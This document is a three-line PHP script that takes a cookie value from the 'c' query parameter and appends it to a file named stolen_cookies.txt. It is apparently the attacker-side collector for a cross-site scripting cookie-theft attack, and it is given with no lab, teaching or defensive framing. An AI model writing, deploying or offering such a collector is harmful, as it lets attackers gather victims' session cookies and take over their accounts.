<?php
$cookie = $_GET['c'] ?? '';
file_put_contents(__DIR__ . "/../uploads/stolen_cookies.txt", $cookie . "\n", FILE_APPEND);